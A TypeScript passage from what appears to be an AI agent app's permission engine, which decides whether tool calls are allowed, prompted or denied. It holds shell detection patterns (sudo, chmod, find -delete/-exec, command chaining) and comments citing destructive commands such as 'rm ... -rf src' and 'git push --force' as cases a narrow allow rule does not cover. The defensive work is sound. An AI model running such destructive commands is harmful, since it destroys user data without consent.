          summary: "The active access profile requires approval before internet access.",
        },
      };
    }

    return {
      decision: "allow",
      reason: {
        type: "other",
        summary: "The active access profile allows this operation within its granted boundary.",
        metadata: {
          accessSandboxMode: profile.sandbox,
          accessApprovalPolicy: profile.approval,
          reviewer: profile.reviewer,
        },
      },
    };
  }

  /**
   * Policy change: Full access lets an agent use the browser and the apps on this computer. The
   * person confirmed exactly that when they turned it on ("internet and connected apps,
   * including computer use"), and its unrestricted shell can open the same pages and apps.
   * Before, each of these calls became an ask, which a profile that never asks refuses, so no
   * agent could open a link.
   *
   * Callers check explicit consent first, so credentials, exports, deletes and location are
   * never covered. Deny rules, blocked domains and administrator policy were applied earlier.
   * The tools keep their own questions: site rules, uploads, saved logins, cards, developer
   * tools, browsing history, and apps that hold passwords or run commands. Taking over the
   * person's own Chrome, the clipboard, AppleScript, environment variables, canvas and phones
   * are not part of this.
   */
  private static isCoveredByFullAccess(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
    profile: RuntimeAccessProfile,
  ): boolean {
    return (
      request.mode === "bypass_permissions" &&
      profile.sandbox === "danger-full-access" &&
      profile.approval === "never" &&
      !facts.isMcp &&
      (isComputerUseToolName(facts.toolName) ||
        FULL_ACCESS_APP_TOOLS.has(facts.toolName) ||
        (facts.toolName.startsWith("browser_") &&
          !wantsPersonalBrowser(facts.toolName, request.toolInput)))
    );
  }

  /**
   * Keep path-boundary denials ahead of mode/rule approval decisions. The
   * concrete file tools perform the same check immediately before touching
   * disk, but doing it here prevents a scoped-profile escape from becoming an
   * unnecessary approval prompt first (and covers high-level artifact tools
   * whose output path is validated inside their handler).
   */
  private static evaluateFilesystemBoundary(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): { decision: PermissionEffect; reason: PermissionDecisionReason } | null {
    const operations = this.extractFilesystemOperations(request, facts.toolName);
    for (const candidate of operations) {
      const result = evaluateWorkspaceFilesystemAccess(
        request.workspace,
        candidate.path,
        candidate.operation,
      );
      if (!HARD_FILESYSTEM_BOUNDARY_REASONS.has(result.reason)) continue;

      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "workspace",
          summary: `Filesystem access denied for ${candidate.operation} "${candidate.path}" by the active access boundary.`,
          metadata: {
            path: result.path,
            operation: candidate.operation,
            policyReason: result.reason,
          },
        },
      };
    }
    return null;
  }

  private static extractFilesystemOperations(
    request: PermissionEngineRequest,
    toolName: string,
  ): Array<{ path: string; operation: AccessFilesystemOperation }> {
    const input =
      request.toolInput &&
      typeof request.toolInput === "object" &&
      !Array.isArray(request.toolInput)
        ? (request.toolInput as Record<string, unknown>)
        : {};
    const operations: Array<{ path: string; operation: AccessFilesystemOperation }> = [];
    const add = (value: unknown, operation: AccessFilesystemOperation): void => {
      if (typeof value !== "string" || !value.trim()) return;
      const normalized = value.trim().replace(/^!+/, "").trim();
      if (!normalized) return;
      operations.push({ path: normalized, operation });
    };
    const addMany = (value: unknown, operation: AccessFilesystemOperation): void => {
      if (!Array.isArray(value)) return;
      for (const item of value) add(item, operation);
    };
    const firstString = (...values: unknown[]): string | undefined => {
      for (const value of values) {
        if (typeof value === "string" && value.trim()) return value;
      }
      return undefined;
    };

    switch (toolName) {
      case "local_photoshop_edit":
        add(input.sourcePath, "read");
        add(input.path, "write");
        add(input.exportPath, "write");
        break;
      case "local_photoshop_create":
      case "native_application_create":
        add(input.path, "write");
        add(input.exportPath, "write");
        break;
      case "local_photoshop_inspect":
      case "local_photoshop_read":
      case "native_application_inspect":
        add(input.path, "read");
        add(input.exportPath, "read");
        break;
      case "copy_file":
        add(input.sourcePath, "read");
        add(input.destPath, "write");
        break;
      case "rename_file":
        add(input.oldPath, "delete");
        add(input.newPath, "write");
        break;
      case "delete_file":
        add(firstString(request.path, input.path, input.filePath), "delete");
        break;
      case "write_file":
      case "edit_file":
      case "create_directory":
      case "take_screenshot":
        add(
          firstString(
            request.path,
            input.path,
            input.file_path,
            input.filePath,
            input.outputPath,
            input.output_path,
            input.filename,
          ),
          "write",
        );
        break;
      case "edit_document": {
        const sourcePath = firstString(request.path, input.sourcePath, input.path);
        add(sourcePath, "read");
        const isReadOnlyAction = input.action === "list_sections";
        add(firstString(input.destPath, isReadOnlyAction ? undefined : sourcePath), "write");
        break;
      }
      case "edit_pdf_region":
        add(firstString(request.path, input.sourcePath, input.path), "read");
        add(firstString(input.destPath, input.outputPath), "write");
        break;
      case "read_files":
        add(input.path, "read");
        addMany(input.patterns, "read");
        break;
      case "monty_transform_file":
        add(firstString(input.inputPath, input.path), "read");
        add(input.outputPath, "write");
        break;
      case "batch_image_process":
        addMany(input.inputPaths, "read");
        add(firstString(input.outputDir, input.outputPath), "write");
        if (Array.isArray(input.operations)) {
          for (const operation of input.operations) {
            if (operation && typeof operation === "object") {
              add((operation as Record<string, unknown>).path, "read");
            }
          }
        }
        break;
      // Skill management tools name a skill, not a file. For a skill in the workspace the
      // registry passes the file the tool would change as the request path
      // (getSkillManagementWorkspaceTarget), so the skill-storage approval sees it. An
      // external skill file keeps the external_file_access handling below.
      case "skill_create":
      case "skill_duplicate":
      case "skill_update":
        if (request.approvalType !== "external_file_access") add(request.path, "write");
        break;
      case "skill_delete":
        if (request.approvalType !== "external_file_access") add(request.path, "delete");
        break;
      default:
        if (FILESYSTEM_READ_TOOLS.has(toolName)) {
          add(
            firstString(
              request.path,
              input.path,
              input.filePath,
              input.file_path,
              input.targetPath,
            ),
            "read",
          );
          // Absolute glob patterns and explicit multi-read paths need their
          // own checks; a relative pattern remains naturally workspace-local.
          addMany(input.paths, "read");
          addMany(input.patterns, "read");
        }
        // create_document with formats may name each output file separately.
        if (toolName === "create_document") {
          const filenames = input.filenames;
          if (Array.isArray(filenames)) addMany(filenames, "write");
          else if (filenames && typeof filenames === "object") {
            addMany(Object.values(filenames as Record<string, unknown>), "write");
          }
        }
        if (FILESYSTEM_WRITE_TOOLS.has(toolName)) {
          add(
            firstString(
              request.path,
              input.outputPath,
              input.output_path,
              input.destPath,
              input.dest_path,
              input.filename,
              input.filePath,
              input.file_path,
              input.path,
            ),
            "write",
          );
        }
        break;
    }

    // Approval requests can arrive with only the top-level path populated.
    // Preserve that compatibility for the known operation class without
    // treating arbitrary network-tool `path` fields as local filesystem paths.
    if (operations.length === 0 && typeof request.path === "string" && request.path.trim()) {
      if (request.approvalType === "external_file_access") {
        add(request.path, "write");
      }
    }

    return operations;
  }

  /** A verifier asking to send a picture or PDF page: its closed network does not decide this. */
  private static isVerifierVisualRequest(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): boolean {
    return (
      isVisualAnalysisConsentRequest(facts.toolName, request.approvalType) &&
      visualAnalysisMayUseNetwork(facts.toolName, request.workspace.permissions)
    );
  }

  private static isNetworkBoundaryFact(facts: PermissionFacts): boolean {
    // Connector actions, MCP calls, location access, and data exports all
    // cross the local execution boundary even when they do not carry a URL.
    // External filesystem approval is deliberately separate: it is governed
    // by the path grant and must not be mislabeled as network access.
    return (
      facts.isNetworkAccess ||
      facts.isMcp ||
      facts.isLocationAccess ||
      facts.isExternalSideEffect ||
      facts.isDataExport
    );
  }

  private static irreversibleCommandNeedsConsent(mode: PermissionMode): {
    decision: PermissionEffect;
    reason: PermissionDecisionReason;
  } {
    return {
      decision: "ask",
      reason: {
        type: "mode",
        mode,
        summary: "A command that can't be undone always requires an explicit prompt.",
      },
    };
  }

  private static evaluateModeDefaults(
    mode: PermissionMode,
    facts: PermissionFacts,
  ): { decision: PermissionEffect; reason: PermissionDecisionReason } {
    switch (mode) {
      case "plan":
        if (
          facts.isReadOnly &&
          !facts.isExternalSideEffect &&
          !facts.isExternalFileAccess &&
          !facts.isMcp
        ) {
          return {
            decision: "allow",
            reason: {
              type: "mode",
              mode,
              summary: "Plan mode allows read-only tools.",
            },
          };
        }
        return {
          decision: "deny",
          reason: {
            type: "mode",
            mode,
            summary: "Plan mode blocks mutating and external tools.",
          },
        };
      case "accept_edits":
        if (
          facts.isShell ||
          facts.isDeleteLike ||
          facts.isExternalSideEffect ||
          facts.isExternalFileAccess ||
          facts.isNonWorkspaceInteraction ||
          facts.isMcp
        ) {
          return {
            decision: "ask",
            reason: {
              type: "mode",
              mode,
              summary:
                "Accept-edits mode still prompts for shell, delete, browser/system, and external actions.",
            },
          };
        }
        return {
          decision: "allow",
          reason: {
            type: "mode",
            mode,
            summary: "Accept-edits mode allows in-workspace reads and edits.",
          },
        };
      case "dangerous_only":
        if (this.isDangerousOnlyPromptWorthy(facts)) {
          return {
            decision: "ask",
            reason: {
              type: "mode",
              mode,
              summary:
                "Dangerous-only mode prompts only for destructive, high-risk, or ambiguous external actions.",
            },
          };
        }
        return {
          decision: "allow",
          reason: {
            type: "mode",
            mode,
            summary:
              "Dangerous-only mode allows safe reads, edits, and non-destructive commands automatically.",
          },
        };
      case "dont_ask":
        if (facts.isIrreversibleCommand) return this.irreversibleCommandNeedsConsent(mode);
        if (facts.isDataExport || facts.isProtectedCredential) {
          return {
            decision: "ask",
            reason: {
              type: "mode",
              mode,
              summary: facts.isProtectedCredential
                ? "Protected credential use always requires an explicit prompt, even in bypass modes."
                : "Data export always requires an explicit prompt, even in bypass modes.",
            },
          };
        }
        return {
          decision: "allow",
          reason: {
            type: "mode",
            mode,
            summary: "Mode allows the action unless a higher-precedence hard policy blocks it.",
          },
        };
      case "bypass_permissions":
        if (facts.isIrreversibleCommand) return this.irreversibleCommandNeedsConsent(mode);
        if (facts.isDataExport || facts.isProtectedCredential) {
          return {
            decision: "ask",
            reason: {
              type: "mode",
              mode,
              summary: facts.isProtectedCredential
                ? "Protected credential use always requires an explicit prompt, even in bypass modes."
                : "Data export always requires an explicit prompt, even in bypass modes.",
            },
          };
        }
        return {
          decision: "allow",
          reason: {
            type: "mode",
            mode,
            summary:
              "Bypass-permissions mode allows the action unless a higher-precedence hard policy blocks it.",
          },
        };
      case "default":
      default:
        if (
          facts.isReadOnly &&
          !facts.isExternalSideEffect &&
          !facts.isNonWorkspaceInteraction &&
          !facts.isMcp
        ) {
          return {
            decision: "allow",
            reason: {
              type: "mode",
              mode: "default",
              summary: "Default mode allows safe read-only actions.",
            },
          };
        }
        return {
          decision: "ask",
          reason: {
            type: "mode",
            mode: "default",
            summary: "Default mode prompts for writes, deletes, shell, and external effects.",
          },
        };
    }
  }

  /** Why this call would need explicit consent at the access boundary (empty when it would not). */
  static explicitConsentKinds(request: PermissionEngineRequest): ExplicitConsentKind[] {
    return this.buildFacts(request).explicitConsentKinds;
  }

  private static buildFacts(request: PermissionEngineRequest): PermissionFacts {
    const toolName = canonicalizeToolName(String(request.toolName || "").trim());
    const approvalType = request.approvalType;
    const rawCommand =
      request.command ||
      this.extractCommand(request.toolInput) ||
      this.extractIrreversibleShellCode(toolName, request.toolInput);
    const normalizedCommand = normalizeCommandPrefix(rawCommand);
    const normalizedPath = this.normalizePathAgainstWorkspace(
      request.workspace.path,
      request.path || this.extractPath(request.toolInput),
    );
    const normalizedServerName = normalizeServerName(
      request.mcpToolPolicy?.serverName || request.serverName || "",
    );
    const normalizedDomain =
      extractDomainFromUrl(
        request.mcpToolPolicy?.endpoint || extractUrlFromToolInput(request.toolInput),
      ) || "";
    const isMcp = Boolean(request.mcpToolPolicy) || toolName.startsWith("mcp_");
    const isHttpRequestReadOnly = this.isReadOnlyHttpRequest(request.toolInput, toolName);
    const isShell =
      approvalType === "run_command" || toolName === "run_command" || toolName === "execute_code";
    const executableCommand = isShell ? maskShellDataArguments(rawCommand) : rawCommand;
    const ordinary = request.allowOrdinaryDeletes === true;
    const isIrreversibleCommand =
      isShell && isIrreversibleShellCommand(rawCommand, { allowNamedFiles: ordinary });
    const consentCommand =
      isShell && ordinary
        ? withoutOrdinaryDeletes(executableCommand, request.workspace.path)
        : executableCommand;
    const isExternalFileAccess = approvalType === "external_file_access";
    const isDeleteLike =
      approvalType === "delete_file" ||
      approvalType === "delete_multiple" ||
      approvalType === "memory_delete" ||
      toolName === "delete_file";
    const isDataExport =
      approvalType === "data_export" ||
      toolName === "analyze_image" ||
      toolName === "read_pdf_visual" ||
      (toolName === "http_request" && !isHttpRequestReadOnly);
    const isLocationAccess =
      approvalType === "location_access" || toolName === "get_current_location";
    const credentialId =
      request.toolInput && typeof request.toolInput === "object"
        ? (request.toolInput as Record<string, unknown>).credentialId
        : undefined;
    // Asking for a secret (request_protected_credential) needs no consent of its own: it only
    // shows the person the "add a secret" card, which is that consent. Sending a saved secret
    // anywhere (web_fetch or http_request with credentialId) still asks every time.
    const isProtectedCredential =
      approvalType === "protected_credential" ||
      ((toolName === "web_fetch" || toolName === "http_request") &&
        typeof credentialId === "string" &&
        credentialId.trim().length > 0);
    const consentKinds: Record<ExplicitConsentKind, boolean> = {
      dangerous_shell:
        isShell &&
        (isIrreversibleCommand ||
          matchesDangerousCommandRule(consentCommand) ||
          isDiskFormatCommand(consentCommand) ||
          runsSensitiveShellCommand(consentCommand)),
      risk_gate: approvalType === "risk_gate",
      delete:
        approvalType === "delete_file" ||
        approvalType === "delete_multiple" ||
        approvalType === "memory_delete" ||
        isDeleteLike,
      data_export: approvalType === "data_export" || isDataExport,
      external_service: approvalType === "external_service" && !request.mcpToolPolicy,
      location: approvalType === "location_access" || isLocationAccess,
      protected_credential: approvalType === "protected_credential" || isProtectedCredential,
      app_action: !isMcp && toolName.endsWith("_action"),
      voice_call: toolName === "voice_call",
      unconfigured_connector: isMcp && !request.mcpToolPolicy,
    };
    const explicitConsentKinds = EXPLICIT_CONSENT_KINDS.filter((kind) => consentKinds[kind]);
    const isExplicitConsentRequired = explicitConsentKinds.length > 0;
    // A video job on the local provider renders on this machine; it reads and
    // writes only workspace files and makes no network request.
    const isLocalVideoCall =
      LOCAL_CAPABLE_VIDEO_TOOLS.has(toolName) &&
      !!request.toolInput &&
      typeof request.toolInput === "object" &&
      (request.toolInput as Record<string, unknown>).provider === "local";
    // Polling a local job only reads its state; the render itself was the
    // write the user approved when generate_video started it.
    const isLocalVideoPoll = isLocalVideoCall && toolName === "get_video_generation_job";
    const isWorkspaceWriteLike = this.isWorkspaceWriteTool(toolName) && !isLocalVideoPoll;
    const isExternalSideEffect =
      (approvalType === "external_service" && !isWorkspaceWriteLike && !request.mcpToolPolicy) ||
      (request.mcpToolPolicy !== undefined && !request.mcpToolPolicy.readOnly) ||
      isLocationAccess ||
      isProtectedCredential ||
      isDataExport ||
      (!isMcp && toolName.endsWith("_action")) ||
      toolName === "voice_call";
    const isCodeExecutionNetworkAccess =
      toolName === "execute_code" &&
      !!request.toolInput &&
      typeof request.toolInput === "object" &&
      (request.toolInput as Record<string, unknown>).allow_network === true;
    const isNetworkAccess =
      approvalType === "network_access" ||
      NETWORK_READ_TOOLS.has(toolName) ||
      NETWORK_CAPABLE_TOOLS.has(toolName) ||
      (NETWORK_TOOL_NAMES.has(toolName) && !isLocalVideoCall) ||
      (toolName === "http_request" && isHttpRequestReadOnly) ||
      isCodeExecutionNetworkAccess ||
      // Classify the command as written, as ShellTools does: collapsing its
      // newlines merges heredoc bodies and separate commands into one line.
      (isShell && isLikelyNetworkShellCommand(rawCommand));
    const isGuestBrowser =
      request.trustedTaskComputer === true && ENVIRONMENT_BROWSER_TOOLS.has(toolName);
    const isNonWorkspaceInteraction =
      !isGuestBrowser && this.isNonWorkspaceInteractionTool(toolName, approvalType);
    const isMutatingTool = this.isMutatingTool(toolName) && !isLocalVideoPoll;
    const isWriteLike =
      isDeleteLike ||
      isShell ||
      isExternalSideEffect ||
      isExternalFileAccess ||
      isExplicitConsentRequired ||
      isMutatingTool;
    const isReadOnly = !isWriteLike;

    const effectClass = isProtectedCredential
      ? "protected_credential"
      : isDataExport
        ? "data_export"
        : isNetworkAccess
          ? "network_read"
          : (inboxEffectClass(toolName, request.toolInput) ?? "ordinary");
    const http =
      toolName === "http_request" || toolName === "web_fetch"
        ? httpPermissionContext(toolName === "web_fetch" ? { credentialId } : request.toolInput)
        : undefined;
    return {
      constraints: {
        effectClass,
        ...(http
          ? {
              http: {
                method: http.method,
                hasBody: http.hasBody,
                hasCustomHeaders: http.hasCustomHeaders,
                ...(http.credentialId ? { credentialId: http.credentialId } : {}),
              },
            }
          : {}),
      },
      toolName,
      normalizedPath,
      normalizedCommand,
      executableCommand,
      rawCommand: rawCommand.trim(),
      isIrreversibleCommand,
      isRemoveCommand: isShell && runsRemoveCommand(consentCommand),
      normalizedServerName,
      normalizedDomain,
      isReadOnly,
      isWriteLike,
      isWorkspaceWriteLike,
      isDeleteLike,
      isShell,
      isExternalFileAccess,
      isDataExport,
      isExternalSideEffect,
      isProtectedCredential,
      isNetworkAccess,
      isNonWorkspaceInteraction,
      isMcp,
      isLocationAccess,
      isExplicitConsentRequired,
      explicitConsentKinds,
    };
  }

  private static isWorkspaceWriteTool(toolName: string): boolean {
    const canonicalToolName = canonicalizeToolName(toolName);
    // TOOL_GROUPS is the app's canonical taxonomy and is checked first. The
    // semantics table below it covers only 14 tools, which is how
    // organize_folder, compile_latex, monty_transform_file,
    // batch_image_process and scratchpad_write — all declared in
    // group:write — ended up classified as read-only, and therefore
    // auto-allowed in default mode and permitted in Plan mode.
    if (isCanonicalWriteToolName(canonicalToolName)) {
      return true;
    }
    if (
      isArtifactGenerationToolName(canonicalToolName) ||
      isFileMutationToolName(canonicalToolName)
    ) {
      return true;
    }
    return [
      "take_screenshot",
      "git_commit",
      "git_merge_to_base",
      "skill_create",
      "skill_duplicate",
      "skill_update",
      "skill_delete",
    ].includes(canonicalToolName);
  }

  private static isMutatingTool(toolName: string): boolean {
    const canonicalToolName = canonicalizeToolName(toolName);
    if (this.isWorkspaceWriteTool(canonicalToolName)) {
      return true;
    }
    // Memory/KG writes persist state beyond the task; classify them
    // as mutations so Plan mode denies them like other writes. (SEC-12)
    if (isMemoryWriteToolName(canonicalToolName)) {
      return true;
    }
    if (canonicalToolName.startsWith("browser_")) {
      return !READ_ONLY_BROWSER_TOOLS.has(canonicalToolName);
    }
    if (canonicalToolName.startsWith("canvas_")) {
      return !READ_ONLY_CANVAS_TOOLS.has(canonicalToolName);
    }
    return [
      "open_url",
      "open_application",
      "open_path",
      "show_in_folder",
      "write_clipboard",
      "click",
      "double_click",
      "move_mouse",
      "drag",
      "scroll",
      "type_text",
      "keypress",
      "wait",
      "git_commit",
      "git_merge_to_base",
    ].includes(canonicalToolName);
  }

  private static isNonWorkspaceInteractionTool(
    toolName: string,
    approvalType?: ApprovalType,
  ): boolean {
    const canonicalToolName = canonicalizeToolName(toolName);
    if (approvalType === "computer_use") return true;
    if (canonicalToolName.startsWith("browser_")) return true;
    if (canonicalToolName.startsWith("canvas_")) return true;
    if (isComputerUseToolName(canonicalToolName)) return true;
    return NON_WORKSPACE_SYSTEM_TOOLS.has(canonicalToolName);
  }

  private static isReadOnlyHttpRequest(toolInput: unknown, toolName: string): boolean {
    if (canonicalizeToolName(toolName) !== "http_request") {
      return false;
    }
    return isReadOnlyHttpRequestInput(toolInput);
  }

  private static isDangerousOnlySafeCommand(command: string): boolean {
    const normalized = String(command || "").trim();
    if (!normalized) {
      return false;
    }

    const lowered = normalized.toLowerCase();
    if (matchesDangerousCommandRule(normalized)) {
      return false;
    }

    // Composite shell expressions can hide side effects that are hard to classify safely.
    if (/&&|\|\||;|`|\$\(|>>?|<<?|\bchmod\b|\bchown\b|\bsudo\b|\btee\b/i.test(normalized)) {
      return false;
    }

    // Keep dangerous_only conservative for shell: allow only an explicit read/test subset.
    if (
      lowered.startsWith("find ") &&
      /-delete|-exec|-ok|-okdir|-execdir|-fprint|-fprintf/i.test(normalized)
    ) {
      return false;
    }

    return SAFE_DANGEROUS_ONLY_COMMAND_PREFIXES.some(
      (prefix) => lowered === prefix || lowered.startsWith(`${prefix} `),
    );
  }

  private static isDangerousOnlyPromptWorthy(facts: PermissionFacts): boolean {
    if (facts.isDeleteLike) {
      return true;
    }
    if (facts.isShell) {
      return (
        facts.isIrreversibleCommand || !this.isDangerousOnlySafeCommand(facts.executableCommand)
      );
    }
    if (facts.toolName === "run_applescript") {
      return true;
    }
    if (facts.isExternalSideEffect || facts.isMcp) {
      return true;
    }
    if (facts.isExternalFileAccess) {
      return true;
    }
    if (facts.isNonWorkspaceInteraction) {
      return true;
    }
    return false;
  }

  private static extractCommand(toolInput: unknown): string {
    const obj =
      toolInput && typeof toolInput === "object" ? (toolInput as Record<string, unknown>) : null;
    return typeof obj?.command === "string" ? obj.command : "";
  }

  /**
   * Shell code given to execute_code, when it can't be taken back. Other code there is limited
   * by the sandbox alone, which doesn't stop `git clean` from deleting files in the workspace.
   */
  private static extractIrreversibleShellCode(toolName: string, toolInput: unknown): string {
    if (toolName !== "execute_code" || !toolInput || typeof toolInput !== "object") return "";
    const { language, code } = toolInput as Record<string, unknown>;
    return language === "shell" && typeof code === "string" && isIrreversibleShellCommand(code)
      ? code
      : "";
  }

  private static extractPath(toolInput: unknown): string {
    const obj =
      toolInput && typeof toolInput === "object" ? (toolInput as Record<string, unknown>) : null;
    if (typeof obj?.path === "string") return obj.path;
    if (typeof obj?.filePath === "string") return obj.filePath;
    if (typeof obj?.targetPath === "string") return obj.targetPath;
    return "";
  }

  private static normalizePathAgainstWorkspace(workspacePath: string, rawPath: string): string {
    const trimmed = String(rawPath || "").trim();
    if (!trimmed) return "";
    return normalizePermissionPath(
      path.isAbsolute(trimmed) ? trimmed : path.join(workspacePath, trimmed),
    );
  }

  /**
   * True when the call goes to a connector with the person's own rules and can change something.
   * Only a locally reviewed read-only tool counts as read-only here: a server's own read-only
   * hint is not enough to skip the person's rules. Full access never asks.
   */
  private static connectorRulesNeedCheck(
    request: PermissionEngineRequest,
    profile: { sandbox?: string; approval?: string } | undefined | null,
  ): boolean {
    const mcp = request.mcpToolPolicy;
    if (!mcp?.rules) return false;
    const fullAccess = profile?.sandbox === "danger-full-access" && profile.approval === "never";
    return mcp.reviewedReadOnly !== true && !fullAccess;
  }

  private static findBestRule(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
    planModeDecides: boolean,
  ): PermissionRule | undefined {
    let matching = request.rules.filter((rule) => this.ruleMatches(rule, facts));
    if (
      matching.some(isStandingVisualConsent) &&
      (planModeDecides || !standingVisualConsentApplies(request))
    ) {
      matching = matching.filter((rule) => !isStandingVisualConsent(rule));
    }
    const candidates = matching
      .map((rule) => ({
        rule: {
          ...rule,
          scope: normalizePermissionScope(rule.scope),
        },
      }))
      .sort((a, b) => {
        const specificityDelta =
          getPermissionScopeSpecificity(b.rule.scope) - getPermissionScopeSpecificity(a.rule.scope);
        if (specificityDelta !== 0) {
          return specificityDelta;
        }

        const sourceDelta =
          (SOURCE_PRECEDENCE[b.rule.source] || 0) - (SOURCE_PRECEDENCE[a.rule.source] || 0);
        if (sourceDelta !== 0) {
          return sourceDelta;
        }

        return (EFFECT_PRECEDENCE[b.rule.effect] || 0) - (EFFECT_PRECEDENCE[a.rule.effect] || 0);
      });
    return candidates[0]?.rule;
  }

  /** Whether an allow rule was saved for this irreversible command, not for something milder. */
  private static allowsIrreversibleCommand(
    rule: PermissionRule,
    scope: PermissionRule["scope"],
    facts: PermissionFacts,
  ): boolean {
    if (scope.kind === "tool") {
      // Made from the auto-approve setting or a task's autonomy, not saved by a person.
      return rule.source !== "legacy_builtin_settings" && !rule.metadata?.legacyAutonomyType;
    }
    if (scope.kind !== "command_prefix" || facts.normalizedCommand === scope.prefix) return true;
    // An allow for `git push` must not also cover `git push --force`. The prefix check runs on
    // text whose newlines became spaces, so more arguments are accepted only for one command.
    return isIrreversibleShellCommand(scope.prefix) && !/[;&|`<>\n\r]|\$\(/.test(facts.rawCommand);
  }

  /**
   * Whether an allow rule was written for this `rm`. What follows an `rm` is more to delete, so an
   * allow for `rm notes.txt` must not also cover `rm notes.txt -rf src`. Only a rule that names
   * nothing to delete (`rm`, `rm -f`) covers other files.
   */
  private static allowsRemoveCommand(
    scope: PermissionRule["scope"],
    facts: PermissionFacts,
  ): boolean {
    if (scope.kind !== "command_prefix" || facts.normalizedCommand === scope.prefix) return true;
    return /^rm(?: -[\w-]+)*$/.test(scope.prefix);
  }

  private static ruleMatches(rule: PermissionRule, facts: PermissionFacts): boolean {
    const scope = normalizePermissionScope(rule.scope);
    // Restrictions keep their breadth. Allows must never gain sensitivity when
    // loaded from legacy storage or reused with a different HTTP operation.
    if (rule.effect === "allow") {
      if (facts.isIrreversibleCommand && !this.allowsIrreversibleCommand(rule, scope, facts))
        return false;
      if (facts.isRemoveCommand && !this.allowsRemoveCommand(scope, facts)) return false;
      // The prefix is compared with text whose newlines became spaces, where a second command on
      // the next line looks like more arguments.
      if (
        scope.kind === "command_prefix" &&
        facts.normalizedCommand !== scope.prefix &&
        startsCommandOnNewLine(facts.rawCommand)
      )
        return false;
      const current = facts.constraints;
      if (scope.effectClass !== undefined && scope.effectClass !== current.effectClass)
        return false;
      const sensitive =
        current.effectClass === "data_export" || current.effectClass === "protected_credential";
      if (sensitive && scope.effectClass === undefined) return false;
      if (
        (current.effectClass === "email_send" || current.effectClass === "calendar_event") &&
        scope.effectClass === undefined &&
        // The task's own autonomy setting names the whole approval type; it is no saved answer.
        !(rule.source === "session" && rule.metadata?.legacyAutonomyType)
      )
        return false;
      if (current.http) {
        if (sensitive && !scope.http) return false;
        if (
          scope.http &&
          (scope.http.method !== current.http.method ||
            scope.http.hasBody !== current.http.hasBody ||
            scope.http.hasCustomHeaders !== current.http.hasCustomHeaders ||
            scope.http.credentialId !== current.http.credentialId)
        )
          return false;
      } else if (scope.http) return false;
    }
    switch (scope.kind) {
      case "tool":
        return scope.toolName === facts.toolName;
      case "domain":
        if (!facts.normalizedDomain || !scope.domain) return false;
        if (scope.toolName && scope.toolName !== facts.toolName) return false;
        if (scope.toolPrefix && !facts.toolName.startsWith(scope.toolPrefix)) return false;
        return facts.normalizedDomain === scope.domain;
      case "path":
        if (!facts.normalizedPath || !scope.path) return false;
        if (scope.toolName && scope.toolName !== facts.toolName) return false;
        return (
          facts.normalizedPath === scope.path ||
          facts.normalizedPath.startsWith(`${scope.path}${path.sep}`) ||
          facts.normalizedPath.startsWith(`${scope.path}/`)
        );
      case "command_prefix":
        return commandMatchesPrefix(facts.normalizedCommand, scope.prefix);
      case "mcp_server":
        return !!facts.normalizedServerName && facts.normalizedServerName === scope.serverName;
      default:
        return false;
    }
  }

  private static buildSuggestions(
    allowPersistence: boolean,
    facts: PermissionFacts,
  ): PermissionPromptActionOption[] {
    const base: PermissionPromptActionOption[] = [
      { action: "deny_once", label: "Deny once", effect: "deny" },
      { action: "allow_once", label: "Allow once", effect: "allow" },
    ];
    if (!allowPersistence) {
      return base;
    }
    const suggestions: PermissionPromptActionOption[] = [
      ...base,
      {
        action: "deny_session",
        label: "Deny for session",
        effect: "deny",
        destination: "session",
      },
      {
        action: "allow_session",
        label: "Allow for session",
        effect: "allow",
        destination: "session",
      },
      {
        action: "deny_workspace",
        label: "Deny for workspace",
        effect: "deny",
        destination: "workspace",
      },
      {
        action: "allow_workspace",
        label: "Allow for workspace",
        effect: "allow",
        destination: "workspace",
      },
    ];
    if (!facts.isLocationAccess && !facts.isProtectedCredential) {
      suggestions.push(
        {
          action: "deny_recurring",
          label: "Deny recurring",
          effect: "deny",
          destination: "recurring",
        },
        {
          action: "allow_recurring",
          label: "Allow recurring",
          effect: "allow",
          destination: "recurring",
        },
      );
    }
    if (!facts.isDataExport) {
      suggestions.push(
        {
          action: "deny_profile",
          label: "Deny for profile",
          effect: "deny",
          destination: "profile",
        },
        {
          action: "allow_profile",
          label: "Allow for profile",
          effect: "allow",
          destination: "profile",
        },
      );
    }
    return suggestions;
  }

  private static buildScopePreview(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): string {
    const scope = this.inferScope(request, facts);
    return summarizePermissionScope(scope);
  }

  static inferScope(
    request: PermissionEngineRequest,
    facts = this.buildFacts(request),
  ): PermissionRuleScope {
    return { ...this.inferScopeTarget(request, facts), ...facts.constraints };
  }

  private static inferScopeTarget(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): PermissionRuleScope {
    if (facts.normalizedDomain && facts.toolName.startsWith("browser_")) {
      return {
        kind: "domain",
        domain: facts.normalizedDomain,
        toolPrefix: "browser_",
      };
    }
    if (facts.normalizedDomain && (facts.isNetworkAccess || facts.isDataExport)) {
      return {
        kind: "domain",
        domain: facts.normalizedDomain,
        ...(facts.toolName ? { toolName: facts.toolName } : {}),
      };
    }
    if (facts.normalizedPath) {
      return {
        kind: "path",
        path: facts.normalizedPath,
        ...(facts.toolName ? { toolName: facts.toolName } : {}),
      };
    }
    if (facts.isShell && facts.normalizedCommand) {
      return {
        kind: "command_prefix",
        prefix: facts.normalizedCommand,
      };
    }
    if (facts.isMcp && facts.normalizedServerName) {
      return {
        kind: "mcp_server",
        serverName: facts.normalizedServerName,
      };
    }
    return {
      kind: "tool",
      toolName: facts.toolName,
    };
  }
}
